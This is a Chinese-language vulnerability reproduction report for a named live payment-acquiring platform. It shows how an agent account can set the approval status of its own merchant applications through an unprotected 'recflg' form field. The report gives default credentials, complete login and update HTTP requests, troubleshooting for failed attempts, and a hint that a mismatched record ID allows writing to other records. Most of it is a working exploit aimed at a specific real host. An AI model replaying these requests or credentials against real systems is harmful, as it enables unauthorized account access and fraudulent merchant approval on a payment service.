# fenrunbao 代理收单平台 wdsd MyShangHuAdd.aspx recflg 写侧越权：代理商可自审自批商户进件（审核闸门由提交方控制）

## 适用面
- ASP.NET WebForms 后台编辑/详情页把审核状态 radio（A待审核/B审核中/C审核通过/E无效）原样渲染给低权角色且无 disabled；
- Update 事件服务端只收表单，不校验「操作者角色 vs 可改字段」与「状态机合法性」；
- 任何「提交方=可审核方」的平台都有同类业务逻辑洞。

## 前置条件
1. 有效代理商账号（本目标为公开默认弱口令 test/888888，机构 JG000010，登录手法见同库 id=561）；
2. 本机构下至少一条进件记录：可用 /MyShangHuAdd.aspx?mainmenuid=28 新增，或经 wdsdm register.aspx?jg=<机构号> 免登录投递（见同库上传条目）后出现在待审核列表。

## 复现步骤

### 1) 登录拿会话（同 Cookie jar）
```
GET / HTTP/1.1
Host: wdsd.fenrunbao.cn
```
→ 取 `__VIEWSTATE`
```
POST / HTTP/1.1
Host: wdsd.fenrunbao.cn
Content-Type: application/x-www-form-urlencoded

Name=test&Pwd=888888&Submit1=确定
```
→ 302 Location: /home.aspx；Set-Cookie: .ASPXAUTH=...; EmployeeId=test

### 2) 确认审核状态以可编辑 radio 暴露给代理商
```
GET /MyShangHuAdd.aspx?id=<进件GUID> HTTP/1.1
Host: wdsd.fenrunbao.cn
Cookie: .ASPXAUTH=<会话>
```
→ 200；`<input id="recflg_0" type="radio" name="recflg" value="A" checked="checked" />` 与 `value="C"`/`value="E"` 的 radio 均无 disabled，前端不禁用。

### 3) 提交 recflg=C（审核通过）
```
POST /MyShangHuAdd.aspx?id=<进件GUID> HTTP/1.1
Host: wdsd.fenrunbao.cn
Cookie: .ASPXAUTH=<会话>
Content-Type: application/x-www-form-urlencoded

__VIEWSTATE=<第 2 步同页 hidden 值>&__VIEWSTATEGENERATOR=C1287137
&__EVENTTARGET=Controlbutton1$ButtonUpdate&__EVENTARGUMENT=
&hidid=<进件GUID>&recflg=C&dailishang=JG000010
&auditremark=<审核备注>&shname=<商户名>&mobile=138xxxxxxxx
&Remark=<备注>&images1=<页内已有值>&images2=<页内已有值>&images3=<页内已有值>&images4=
```
→ 200 `<script language='javascript'>alert('更新成功')</script>`

### 4) 复核状态真实变更（三视图一致）
- GET 详情页 → `recflg=C` checked；
- GET /MyShangHu.aspx?mainmenuid=10&recflg=C → 「审核通过」列表含该 id；
- GET /MyShangHu.aspx?mainmenuid=287&recflg=A → 「待审核」列表已不含该 id。

## 判据（什么算命中）
第 3 步 alert('更新成功') + 第 4 步三个视图一致变化 → 服务端接受代理商写入审核状态并持久化，审核闸门由提交方控制成立。

## 失败时的常见原因
- `__VIEWSTATE` 未带或过期 → 事件不触发：同一会话先 GET 再立即 POST；
- `__EVENTTARGET` 必须是页面实际更新按钮 UniqueID `Controlbutton1$ButtonUpdate`，写错 = 无操作返回；
- 业务必填域（shname/mobile/images1-3 等）缺失 → 服务端业务校验 return，看不到「更新成功」；
- `hidid` 与 URL id 不一致会更新到别的记录（既是坑也是横向写入口，测试时注意）；
- 测试纪律：只动自有租户/机构（本例 JG000010）的记录，不触其他机构数据。

## 影响定性
- 纵向越权 + 业务审核绕过：任何代理商可自审自批自己的商户进件，绕过平台对上游收单平台的审核闸门；
- 可批量伪造「审核通过」商户资料；配合同库 wdsdm 匿名投递条目（免登录上传/投递），「投递→自批」全程免平台人工参与；
- 与同库 id=568 的 /MyShangHuAdd.aspx?id 报错注入同页不同面：那是读侧注入，本条是写侧业务逻辑。

## 实测环境与边界
2026-11-04 05:4x–06:0x (+08)，python3 requests，脚本 wd.py/idor_list.py（工作目录 data/tasks/14/i2624）；原始响应留档 detail_e1a0cd93.html、p_*.html。仅对厂商自营测试租户 test/JG000010 的自有记录操作。